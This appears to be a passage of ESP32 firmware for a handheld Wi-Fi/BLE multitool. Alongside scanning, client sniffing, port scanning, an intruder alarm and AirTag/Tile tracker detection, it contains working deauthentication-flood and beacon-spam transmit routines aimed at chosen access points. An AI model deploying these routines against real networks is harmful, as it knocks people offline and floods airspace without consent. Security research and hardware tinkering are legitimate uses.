  {{0x20,0x4E,0x7F},"Netgear"},{{0x28,0xC6,0x8E},"Netgear"},{{0x2C,0x30,0x33},"Netgear"},{{0x44,0x94,0xFC},"Netgear"},{{0xA0,0x40,0xA0},"Netgear"},{{0xC0,0x3F,0x0E},"Netgear"},
  {{0x00,0x15,0x6D},"Ubiquiti"},{{0x24,0xA4,0x3C},"Ubiquiti"},{{0x44,0xD9,0xE7},"Ubiquiti"},{{0x68,0x72,0x51},"Ubiquiti"},{{0x78,0x8A,0x20},"Ubiquiti"},{{0xB4,0xFB,0xE4},"Ubiquiti"},{{0xDC,0x9F,0xDB},"Ubiquiti"},{{0xFC,0xEC,0xDA},"Ubiquiti"},
  {{0x00,0x18,0x0A},"Meraki"},{{0x88,0x15,0x44},"Meraki"},{{0xE0,0x55,0x3D},"Cisco"},{{0x2C,0x3F,0x38},"Cisco"},{{0x68,0xBD,0xAB},"Cisco"},
  {{0x00,0x0E,0x58},"Sonos"},{{0x34,0x7E,0x5C},"Sonos"},{{0x48,0xA6,0xB8},"Sonos"},{{0x78,0x28,0xCA},"Sonos"},{{0xB8,0xE9,0x37},"Sonos"},
  {{0x08,0x05,0x81},"Roku"},{{0xAC,0x3A,0x7A},"Roku"},{{0xB0,0xA7,0x37},"Roku"},{{0xB8,0x3E,0x59},"Roku"},{{0xCC,0x6D,0xA0},"Roku"},{{0xDC,0x3A,0x5E},"Roku"},
  {{0x00,0x1E,0x75},"LG"},{{0x2C,0x54,0x91},"LG"},{{0x34,0xFC,0xEF},"LG"},{{0x88,0xC9,0xD0},"LG"},{{0xA8,0x16,0xB2},"LG"},{{0xC4,0x36,0x6C},"LG"},
  {{0x00,0x24,0xBE},"Sony"},{{0x30,0xF9,0xED},"Sony"},{{0x54,0x42,0x49},"Sony"},{{0xA0,0xE4,0x53},"Sony"},{{0xFC,0xF1,0x52},"Sony"},
};
const int OUI_N = sizeof(ouiTable)/sizeof(ouiTable[0]);
const char* ouiLookup(const uint8_t* mac) {
  if (mac[0] & 0x02) return "random";                 // locally-administered = randomized
  for (int i = 0; i < OUI_N; i++)
    if (ouiTable[i].p[0]==mac[0] && ouiTable[i].p[1]==mac[1] && ouiTable[i].p[2]==mac[2]) return ouiTable[i].v;
  return nullptr;
}
// table-only lookup (no randomized-bit check) — used for BLE addresses
const char* ouiVendor(const uint8_t* p3) {
  for (int i = 0; i < OUI_N; i++)
    if (ouiTable[i].p[0]==p3[0] && ouiTable[i].p[1]==p3[1] && ouiTable[i].p[2]==p3[2]) return ouiTable[i].v;
  return nullptr;
}

void wifiDoScan() {
  WiFi.mode(WIFI_STA); WiFi.disconnect();
  int n = WiFi.scanNetworks(false, true);
  apCount = 0;
  for (int i = 0; i < n && apCount < MAX_AP; i++) {
    ApInfo& a = apList[apCount];
    memcpy(a.bssid, WiFi.BSSID(i), 6);
    a.ch = WiFi.channel(i); a.rssi = WiFi.RSSI(i);
    WiFi.SSID(i).toCharArray(a.ssid, 33);
    a.enc = (WiFi.encryptionType(i) != WIFI_AUTH_OPEN);
    addBlip(L_WIFI, a.rssi, false);
    apCount++;
  }
  WiFi.scanDelete();
}

void wifiTrack(int idx) {
  uint8_t bssid[6]; memcpy(bssid, apList[idx].bssid, 6);
  String ssid = String(apList[idx].ssid); int rssi = apList[idx].rssi; uint32_t lastClick=0;
  WiFi.mode(WIFI_STA);
  while (true) {
    int n = WiFi.scanNetworks(false, true);
    for (int i=0;i<n;i++) if (memcmp(WiFi.BSSID(i), bssid, 6)==0) rssi=WiFi.RSSI(i);
    WiFi.scanDelete();
    uint32_t t0=millis();
    while (millis()-t0 < 1400) {
      readEncoder();
      int interval = map(constrain(rssi,-90,-30), -90,-30, 650, 35);
      if (millis()-lastClick > (uint32_t)interval) { geigerClick(); lastClick=millis(); }
      uint16_t bc = rssi>-50?TFT_RED:rssi>-70?TFT_ORANGE:TFT_GREEN;
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
      canvas.setTextColor(theme.accent); canvas.drawString("TRACK (geiger)", 6, 4);
      canvas.setTextColor(theme.text); canvas.drawString(ssid.substring(0,22), 6, 24);
      int bar = map(constrain(rssi,-90,-30),-90,-30,0,SCR_W-20);
      canvas.drawRect(9,63,SCR_W-18,18,theme.text); canvas.fillRect(10,64,bar,16,bc);
      canvas.setTextColor(bc); canvas.setTextDatum(MC_DATUM);
      canvas.drawString(String(rssi)+" dBm  "+String(rssi>-50?"HOT":rssi>-70?"warm":"cold"), SCR_W/2, 100);
      canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM); canvas.drawString("back=exit", 6, SCR_H-12);
      canvas.pushSprite(0,0);
      if (backPressed()) { WiFi.mode(WIFI_OFF); return; }
      delay(12);
    }
  }
}

void wifiScanAPs() {
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
  canvas.drawString("Wi-Fi scanning...", 6, 6); canvas.pushSprite(0,0);
  wifiDoScan();
  int sel=0; long lp=encoder.getPosition();
  while (true) {
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p;
    if (d && apCount) { sel=(sel+(d>0?1:apCount-1))%apCount; Serial.printf("[wifi] cursor %d/%d\n", sel, apCount); }
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("Wi-Fi  "+String(apCount)+" AP", 4, 2);
    int top=sel<9?0:sel-8, yy=16;
    for (int i=top;i<apCount && yy<SCR_H-13;i++){ ApInfo&a=apList[i];
      if (i==sel) canvas.fillRect(2, yy-1, SCR_W-4, 13, theme.accent);   // solid cursor bar
      uint16_t c = i==sel?TFT_BLACK:(a.rssi>-60?TFT_GREEN:a.rssi>-75?TFT_YELLOW:TFT_RED);
      canvas.setTextColor(c); canvas.drawString((i==sel?">":" ")+String(a.rssi)+(a.enc?" ":"o")+String(a.ssid).substring(0,14)+" c"+String(a.ch), 4, yy); yy+=13; }
    canvas.setTextColor(theme.text); canvas.drawString("click=track  back=exit", 4, SCR_H-11);
    canvas.pushSprite(0,0);
    readEncoder();                                          // extra tick
    if (selPressed() && apCount) {
      Serial.printf("[wifi] LOCK sel=%d %s\n", sel, apList[sel].ssid);
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
      canvas.setTextColor(theme.accent); canvas.drawString(">> LOCKED", SCR_W/2, SCR_H/2-12);
      canvas.setTextColor(theme.text);   canvas.drawString(String(apList[sel].ssid).substring(0,20), SCR_W/2, SCR_H/2+10);
      canvas.pushSprite(0,0); beep(2000, 45); delay(260); canvas.setTextDatum(TL_DATUM);
      wifiTrack(sel);
      lp = encoder.getPosition();
    }
    if (backPressed()) break;
    delay(12);
  }
  logCapture("wifi", String(apCount)+" APs");
}

void snifferCB(void* buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* pl = p->payload;
  if ((pl[0] & 0xFC) == 0x40) probeCount++;       // probe request
  const uint8_t* src = pl + 10;                    // addr2 = source
  for (int i=0;i<staCount;i++){ bool same=true; for(int j=0;j<6;j++) if(staList[i][j]!=src[j]){same=false;break;} if(same) return; }
  if (staCount < MAX_STA) { for(int j=0;j<6;j++) staList[staCount][j]=src[j]; staCount++; }
}

void wifiSniffClients() {
  staCount = 0; probeCount = 0;
  WiFi.mode(WIFI_STA);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&snifferCB);
  int ch = 1; uint32_t hop = millis();
  while (true) {
    readEncoder();
    if (millis()-hop > 250) { ch = ch%13 + 1; esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE); hop = millis(); }
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("ch"+String(ch)+"  dev:"+String(staCount)+"  probes:"+String(probeCount), 4, 4);
    int y = 20;
    for (int i=0;i<staCount && y<SCR_H-12;i++){
      uint8_t* mc = staList[i]; const char* v = ouiLookup(mc);
      char m[44];
      snprintf(m,sizeof(m),"%02X:%02X:%02X:%02X:%02X:%02X %s", mc[0],mc[1],mc[2],mc[3],mc[4],mc[5], v?v:"?");
      canvas.drawString(m,4,y); y+=12;
    }
    canvas.drawString("back=exit", 4, SCR_H-12);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
  esp_wifi_set_promiscuous(false);
}

void wifiDeauth() {
  if (apCount == 0) {
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("scanning...", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); wifiDoScan();
  }
  if (apCount == 0) return;
  int sel = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p = encoder.getPosition(); int d = p-lp; lp = p;
    if (d) sel = (sel + (d>0?1:apCount-1)) % apCount;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("Deauth target:", 6, 6);
    int top = sel < 6 ? 0 : sel-5;
    for (int i=top;i<apCount && i<top+6;i++){ canvas.setTextColor(i==sel?theme.hi:theme.text);
      canvas.drawString((i==sel?"> ":"  ")+String(apList[i].ssid).substring(0,16)+" c"+String(apList[i].ch), 6, 30+(i-top)*18); }
    canvas.setTextColor(theme.text); canvas.drawString("click=ARM  back=cancel", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (selPressed()) break;
    if (backPressed()) return;
  }
  if (!confirmArm("WIFI DEAUTH")) return;
  ApInfo& ap = apList[sel];
  memcpy(deauthFrame+10, ap.bssid, 6); memcpy(deauthFrame+16, ap.bssid, 6);
  ledsAll(leds.Color(90,0,0));
  esp_wifi_set_channel(ap.ch, WIFI_SECOND_CHAN_NONE);
  while (true) {
    esp_err_t e = ESP_OK;
    for (int i=0;i<64;i++) e = esp_wifi_80211_tx(WIFI_IF_STA, deauthFrame, sizeof(deauthFrame), false);
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
    canvas.setTextColor(TFT_RED); canvas.drawString("DEAUTH", SCR_W/2, 38);
    canvas.setTextColor(theme.text); canvas.drawString(String(ap.ssid).substring(0,18), SCR_W/2, 64);
    canvas.drawString("ch"+String(ap.ch), SCR_W/2, 86);
    if (e == ESP_OK) { canvas.setTextColor(TFT_GREEN);  canvas.drawString("frames TX", SCR_W/2, 110); }
    else              { canvas.setTextColor(TFT_ORANGE); canvas.drawString("blocked - add -zmuldefs flag", SCR_W/2, 110); }
    canvas.setTextColor(theme.text); canvas.drawString("back=STOP", SCR_W/2, SCR_H-16);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
    delay(1);                                          // yield to RTOS (no WDT reset on long runs)
  }
  ledsAll(0);
}

void wifiBeaconSpam() {
  if (!confirmArm("BEACON SPAM")) return;
  const char** names = ratSsids; const int NN = RAT_SSID_N; uint8_t pkt[128]; int ch = 1;
  ledsAll(leds.Color(90,0,0));
  while (true) {
    for (int n=0;n<NN;n++) {
      int len = 0;
      memcpy(pkt, beaconHdr, 24); len = 24;
      for (int j=10;j<16;j++) pkt[j] = random(256);
      for (int j=16;j<22;j++) pkt[j] = pkt[j-6];
      uint8_t fixed[12] = {0,0,0,0,0,0,0,0, 0x64,0x00, 0x21,0x04}; memcpy(pkt+len, fixed, 12); len += 12;
      int sl = strlen(names[n]); pkt[len++]=0x00; pkt[len++]=sl; memcpy(pkt+len, names[n], sl); len += sl;
      pkt[len++]=0x03; pkt[len++]=0x01; pkt[len++]=ch;
      uint8_t rates[] = {0x01,0x08,0x82,0x84,0x8b,0x96,0x24,0x30,0x48,0x6c}; memcpy(pkt+len, rates, 10); len += 10;
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      esp_wifi_80211_tx(WIFI_IF_STA, pkt, len, false);
    }
    ch = ch%13 + 1;
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
    canvas.setTextColor(TFT_RED); canvas.drawString("BEACON SPAM", SCR_W/2, 55);
    canvas.setTextColor(theme.text); canvas.drawString(String(NN)+" SSIDs  back=STOP", SCR_W/2, 85);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
    delay(1);                                          // yield to RTOS
  }
  ledsAll(0);
}

bool wifiConnected = false;

// Encoder-driven on-screen text entry (no keyboard on this board)
void textEntry(const char* prompt, char* out, int maxlen) {
  const char* cs = "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ-_. !@#";
  int clen = strlen(cs), total = clen + 2;   // +DEL +OK
  int idx = 0, pos = 0; out[0] = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p = encoder.getPosition(); int d = p-lp; lp = p;
    if (d) idx = (idx + (d>0?1:total-1)) % total;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString(prompt, 6, 4);
    canvas.setTextColor(theme.text);  canvas.drawString(String(out)+"_", 6, 26);
    String sel = idx<clen ? String(cs[idx]) : (idx==clen ? "<DEL>" : "<OK>");
    canvas.setTextColor(theme.hi); canvas.setTextSize(2); canvas.drawString(sel, 6, 56); canvas.setTextSize(1);
    canvas.setTextColor(theme.text); canvas.drawString("rotate=char  click=pick", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (selPressed()) {
      if (idx < clen) { if (pos < maxlen-1) { out[pos++] = cs[idx]; out[pos] = 0; } }
      else if (idx == clen) { if (pos > 0) out[--pos] = 0; }
      else break;                                  // OK
    }
    if (backPressed()) { out[0] = 0; break; }       // cancel
  }
}

// ---- Saved Wi-Fi networks (NVS namespace "wknown", up to 8, ring buffer) ----
void wifiSaveNetwork(const char* ssid, const char* pass){
  if(!ssid || !ssid[0]) return;
  prefs.begin("wknown", false);
  int tot=prefs.getInt("n",0), m=tot>8?8:tot, slot=-1;
  for(int i=0;i<m;i++){ if(prefs.getString(("s"+String(i)).c_str(),"")==ssid){ slot=i; break; } }
  if(slot<0){ slot=tot%8; prefs.putInt("n", tot+1); }
  prefs.putString(("s"+String(slot)).c_str(), ssid);
  prefs.putString(("p"+String(slot)).c_str(), pass);
  prefs.end();
}
bool wifiLoadPass(const char* ssid, char* out, size_t n){
  prefs.begin("wknown", true);
  int tot=prefs.getInt("n",0), m=tot>8?8:tot; bool found=false;
  for(int i=0;i<m;i++){ if(prefs.getString(("s"+String(i)).c_str(),"")==ssid){ String p=prefs.getString(("p"+String(i)).c_str(),""); strncpy(out,p.c_str(),n-1); out[n-1]=0; found=true; break; } }
  prefs.end(); return found;
}
int wifiLoadSaved(String* ssids, String* passes, int maxn){
  prefs.begin("wknown", true);
  int tot=prefs.getInt("n",0), m=tot>8?8:tot, n=0;
  for(int i=0;i<m && n<maxn;i++){ String s=prefs.getString(("s"+String(i)).c_str(),""); if(s.length()){ ssids[n]=s; passes[n]=prefs.getString(("p"+String(i)).c_str(),""); n++; } }
  prefs.end(); return n;
}
void wifiShowResult(const String& ssid);   // defined below
void wifiSavedConnect(){
  String ss[8], pp[8]; int n=wifiLoadSaved(ss,pp,8);
  if(n==0){ canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM); canvas.drawString("no saved networks",SCR_W/2,SCR_H/2); canvas.pushSprite(0,0); delay(1400); return; }
  int sel=0; long lp=encoder.getPosition(); bool go=false;
  while(true){ readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p; if(d) sel=(sel+(d>0?1:n-1))%n;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM); canvas.setTextColor(theme.accent); canvas.drawString("SAVED NETWORKS",6,6);
    int top=sel<6?0:sel-5; for(int i=top;i<n&&i<top+6;i++){ canvas.setTextColor(i==sel?theme.hi:theme.text); canvas.drawString((i==sel?"> ":"  ")+ss[i].substring(0,16),6,30+(i-top)*18); }
    canvas.setTextColor(theme.text); canvas.drawString("click=connect  back=exit",6,SCR_H-12); canvas.pushSprite(0,0);
    if(selPressed()){go=true;break;} if(backPressed())return; delay(12);
  }
  if(!go) return;
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM); canvas.drawString("connecting...",SCR_W/2,SCR_H/2); canvas.pushSprite(0,0);
  WiFi.mode(WIFI_STA); WiFi.begin(ss[sel].c_str(), pp[sel].c_str());
  uint32_t t0=millis(); while(WiFi.status()!=WL_CONNECTED && millis()-t0<12000) delay(200);
  wifiConnected=(WiFi.status()==WL_CONNECTED);
  if(wifiConnected){ configTzTime("EST5EDT,M3.2.0,M11.1.0","pool.ntp.org","time.nist.gov"); timeSynced=true; }
  wifiShowResult(ss[sel]);
}
void wifiShowResult(const String& ssid){
  while(true){
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(wifiConnected?TFT_GREEN:TFT_RED); canvas.drawString(wifiConnected?"CONNECTED":"FAILED",6,6);
    canvas.setTextColor(theme.text); canvas.drawString(ssid.substring(0,18),6,26);
    if(wifiConnected){ canvas.drawString("IP:  "+WiFi.localIP().toString(),6,48); canvas.drawString("GW:  "+WiFi.gatewayIP().toString(),6,66); }
    canvas.drawString("back=exit",6,SCR_H-12); canvas.pushSprite(0,0);
    if(backPressed()) return; delay(20);
  }
}
void wifiConnect() {
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("scanning...", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
  wifiDoScan();
  if (apCount == 0) return;
  int sel = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p = encoder.getPosition(); int d = p-lp; lp = p;
    if (d) sel = (sel + (d>0?1:apCount-1)) % apCount;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("Connect to:", 6, 6);
    int top = sel < 6 ? 0 : sel-5;
    for (int i=top;i<apCount && i<top+6;i++){ canvas.setTextColor(i==sel?theme.hi:theme.text);
      canvas.drawString((i==sel?"> ":"  ")+String(apList[i].ssid).substring(0,15)+(apList[i].enc?" *":""), 6, 30+(i-top)*18); }
    canvas.setTextColor(theme.text); canvas.drawString("click=pick  back=cancel", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (selPressed()) break;
    if (backPressed()) return;
  }
  char pass[64] = "";
  bool known = apList[sel].enc && wifiLoadPass(apList[sel].ssid, pass, 64);   // auto-fill saved password
  if (apList[sel].enc && !known) textEntry("Wi-Fi password:", pass, 64);
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM);
  canvas.drawString(known?"connecting (saved)...":"connecting...", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
  WiFi.mode(WIFI_STA); WiFi.begin(apList[sel].ssid, pass);
  uint32_t t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis()-t0 < 12000) delay(200);
  wifiConnected = (WiFi.status() == WL_CONNECTED);
  if (!wifiConnected && known) {                 // saved password failed (changed?) -> prompt once and retry
    pass[0]=0; textEntry("Wi-Fi password:", pass, 64);
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM); canvas.drawString("connecting...", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
    WiFi.begin(apList[sel].ssid, pass); t0=millis(); while (WiFi.status()!=WL_CONNECTED && millis()-t0<12000) delay(200); wifiConnected=(WiFi.status()==WL_CONNECTED);
  }
  if (wifiConnected) { wifiSaveNetwork(apList[sel].ssid, pass); configTzTime("EST5EDT,M3.2.0,M11.1.0", "pool.ntp.org", "time.nist.gov"); timeSynced = true; }   // save creds + NTP clock
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(wifiConnected?TFT_GREEN:TFT_RED);
    canvas.drawString(wifiConnected?"CONNECTED":"FAILED", 6, 6);
    canvas.setTextColor(theme.text);
    if (wifiConnected) {
      canvas.drawString("IP:  "+WiFi.localIP().toString(), 6, 30);
      canvas.drawString("GW:  "+WiFi.gatewayIP().toString(), 6, 48);
      canvas.drawString("Mask:"+WiFi.subnetMask().toString(), 6, 66);
    }
    canvas.drawString("back=exit", 6, SCR_H-12); canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
}

const uint16_t scanPorts[] = {21,22,23,25,53,80,110,135,139,143,443,445,554,587,993,995,1723,1883,3306,3389,5900,8080,8443,9100};
const int SCANP_N = sizeof(scanPorts)/sizeof(scanPorts[0]);

void netScan() {
  if (!wifiConnected || WiFi.status() != WL_CONNECTED) {
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("connect to Wi-Fi first", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1500); return;
  }
  IPAddress ip = WiFi.localIP(), mask = WiFi.subnetMask();
  IPAddress base(ip[0]&mask[0], ip[1]&mask[1], ip[2]&mask[2], ip[3]&mask[3]);
  IPAddress hosts[20]; int hn = 0;
  const uint16_t dports[] = {80,443,22,445};
  for (int h = 1; h <= 254 && hn < 20; h++) {
    if (backPressed()) break;
    IPAddress t(base[0],base[1],base[2],h);
    bool up = false;
    for (int dp=0; dp<4 && !up; dp++) { WiFiClient c; if (c.connect(t, dports[dp], 90)) { up = true; c.stop(); } }
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("discover ."+String(h)+"  up:"+String(hn), 4, 4);
    for (int i=0;i<hn;i++) canvas.drawString(hosts[i].toString(), 4, 22+i*12);
    canvas.drawString("back=stop", 4, SCR_H-12); canvas.pushSprite(0,0);
    if (up) hosts[hn++] = t;
  }
  if (hn == 0) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM); canvas.drawString("no hosts found", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1500); return; }
  int sel = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p = encoder.getPosition(); int d = p-lp; lp = p;
    if (d) sel = (sel + (d>0?1:hn-1)) % hn;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("Port-scan host:", 6, 6);
    for (int i=0;i<hn && i<8;i++){ canvas.setTextColor(i==sel?theme.hi:theme.text); canvas.drawString((i==sel?"> ":"  ")+hosts[i].toString(), 6, 26+i*16); }
    canvas.setTextColor(theme.text); canvas.drawString("click=scan  back=exit", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (selPressed()) break;
    if (backPressed()) return;
  }
  IPAddress th = hosts[sel]; String openList = "";
  for (int i=0;i<SCANP_N;i++) {
    if (backPressed()) break;
    WiFiClient c; bool o = c.connect(th, scanPorts[i], 250); if (o) c.stop();
    if (o) openList += String(scanPorts[i]) + " ";
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString(th.toString()+"  :"+String(scanPorts[i]), 4, 4);
    canvas.setTextColor(TFT_GREEN); canvas.drawString("open: "+openList.substring(0,34), 4, 26);
    if (openList.length()>34) canvas.drawString(openList.substring(34,68), 4, 42);
    canvas.pushSprite(0,0);
  }
  logCapture("portscan", th.toString()+" open:"+openList);
  canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM); canvas.drawString("done - back=exit", 4, SCR_H-12); canvas.pushSprite(0,0);
  while (true) { readEncoder(); if (backPressed()) break; delay(20); }
}

// Prowl-style dashboard for the JOINED network: the Guard Rat reacts to the LAN
// instead of the airspace. Green = quiet, amber = still learning, red = a new
// device just appeared (possible intruder).
void drawNetGuard(int threat, int hosts, int news, const String& lastNew, int probing, const String& subnet) {
  canvas.fillSprite(theme.bg);
  uint16_t mood = threat==0?TFT_GREEN : threat<=2?TFT_ORANGE : TFT_RED;
  const uint16_t* ratImg = threat==0 ? ratGreen : threat<=2 ? ratAmber : ratRed;
  int ix = 6, iy = 10;
  canvas.setSwapBytes(true); canvas.pushImage(ix, iy, RAT_W, RAT_H, ratImg); canvas.setSwapBytes(false);
  canvas.drawRoundRect(ix-2, iy-2, RAT_W+4, RAT_H+4, 6, mood);
  canvas.setTextDatum(TL_DATUM);
  canvas.setTextColor(theme.accent); canvas.drawString("NET GUARD", 166, 8);
  canvas.setTextColor(mood); canvas.drawString(threat==0?"quiet":threat<=2?"watching":"NEW DEVICE!", 166, 28);
  canvas.setTextColor(theme.text);
  canvas.drawString("net "+subnet, 166, 50);
  canvas.drawString("hosts:"+String(hosts), 166, 66);
  canvas.drawString("new:"+String(news), 166, 82);
  canvas.setTextColor(news?TFT_GREEN:theme.text); canvas.drawString(lastNew.substring(0,16), 166, 98);
  canvas.setTextColor(TFT_DARKGREY); canvas.drawString("scan ."+String(probing), 166, 114);
  canvas.setTextColor(theme.text); canvas.drawString("back=exit", 166, SCR_H-14);
  canvas.pushSprite(0,0);
}
void runNetGuard() {
  if (!wifiConnected || WiFi.status() != WL_CONNECTED) {
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("connect to Wi-Fi first", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1500); return;
  }
  IPAddress ip = WiFi.localIP(), mask = WiFi.subnetMask();
  IPAddress base(ip[0]&mask[0], ip[1]&mask[1], ip[2]&mask[2], ip[3]&mask[3]);
  String subnet = String(base[0])+"."+String(base[1])+"."+String(base[2])+".0";
  static bool seen[256]; for (int i=0;i<256;i++) seen[i]=false;
  int hosts = 0, news = 0, threat = 2; String lastNew = "(baselining)";
  bool baseline = true; uint32_t lastNewMs = 0;
  const uint16_t dports[] = {80,443,22,445};
  while (true) {
    for (int h=1; h<=254; h++) {
      readEncoder();
      if (backPressed()) { ledsAll(0); WiFi.mode(WIFI_STA); return; }
      IPAddress t(base[0],base[1],base[2],h);
      bool up = false;
      for (int dp=0; dp<4 && !up; dp++){ WiFiClient c; if (c.connect(t, dports[dp], 60)){ up=true; c.stop(); } }
      if (up && !seen[h]) {
        seen[h]=true; hosts++;
        if (!baseline) {                               // intruder after baseline
          news++; lastNew=t.toString(); lastNewMs=millis(); threat=3;
          ledsAll(leds.Color(90,0,0)); if (i2sReady) beep(2600,70);
          logCapture("netguard","NEW "+lastNew);
        }
      }
      if (!baseline && threat>=3 && millis()-lastNewMs>8000) threat = 1;   // red -> watchful
      uint32_t col = threat==0?leds.Color(0,25,0) : threat<=2?leds.Color(40,22,0) : leds.Color(80,0,0);
      if (!(threat>=3 && millis()-lastNewMs<400)) ledsAll(col);
      drawNetGuard(threat, hosts, news, baseline?"(baselining)":lastNew, h, subnet);
    }
    if (baseline) { baseline=false; threat=0; lastNew="none yet"; logCapture("netguard","baseline "+String(hosts)+" hosts"); }
  }
}

void runPortalLab();   // educational captive-portal lab (defined with the WebUI below)
void runWifi() {
  const char* items[] = { "Scan APs", "Sniff clients", "Connect to AP", "Saved nets", "Net scan (ports)",
                          "Net Guard (IDS)", "Deauth  (TX)", "Beacon spam (TX)", "Portal lab (edu)" };
  const int N = 9; int idx = 0; long lp = encoder.getPosition();
  WiFi.mode(WIFI_STA);
  while (true) {
    readEncoder(); long p = encoder.getPosition(); int d = p-lp; lp = p;
    if (d) idx = (idx + (d>0?1:N-1)) % N;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("WI-FI", 10, 4);
    for (int i=0;i<N;i++){ canvas.setTextColor(i==idx?theme.hi:((i==6||i==7)?TFT_RED:theme.text));
      canvas.drawString((i==idx?"> ":"  ")+String(items[i]), 10, 18+i*17); }
    canvas.pushSprite(0,0);
    if (selPressed()) {
      if (idx==0) wifiScanAPs(); else if (idx==1) wifiSniffClients();
      else if (idx==2) wifiConnect(); else if (idx==3) wifiSavedConnect(); else if (idx==4) netScan(); else if (idx==5) runNetGuard();
      else if (idx==6) wifiDeauth(); else if (idx==7) wifiBeaconSpam(); else runPortalLab();
      lp = encoder.getPosition();
      if (!wifiConnected) WiFi.mode(WIFI_STA);     // keep the link if we just connected
    }
    if (backPressed()) { WiFi.mode(WIFI_OFF); wifiConnected = false; screen = SCR_HOME; return; }
  }
}

// ===========================================================================
//  BLE SCAN (working) — device-type ID + tracker detection (red + alert)
//  Tracker company IDs: Apple 0x004C (FindMy/AirTag), Tile 0x0157,
//  Samsung SmartTag 0x0075, Chipolo etc. (extend the table as you learn more)
// ===========================================================================
String bleTypeFromAdv(const NimBLEAdvertisedDevice* d, bool& isTracker) {
  isTracker = false;
  if (d->haveManufacturerData()) {
    std::string m = d->getManufacturerData();
    if (m.size() >= 2) {
      uint16_t cid = (uint8_t)m[0] | ((uint8_t)m[1] << 8);
      switch (cid) {
        case 0x004C:  // Apple
          if (m.size() >= 4 && (uint8_t)m[2] == 0x12) { isTracker = true; return "AirTag/FindMy"; }
          return "Apple device";
        case 0x0157: isTracker = true; return "Tile tracker";
        case 0x0075: isTracker = true; return "Samsung Tag";
        case 0x0006: return "Microsoft";
        case 0x00E0: return "Google";
      }
    }
  }
  if (d->haveServiceUUID() && d->isAdvertisingService(NimBLEUUID("feed"))) { isTracker = true; return "Tile"; }
  return d->haveName() ? String(d->getName().c_str()) : "BLE device";
}

#define BLE_MAX 40
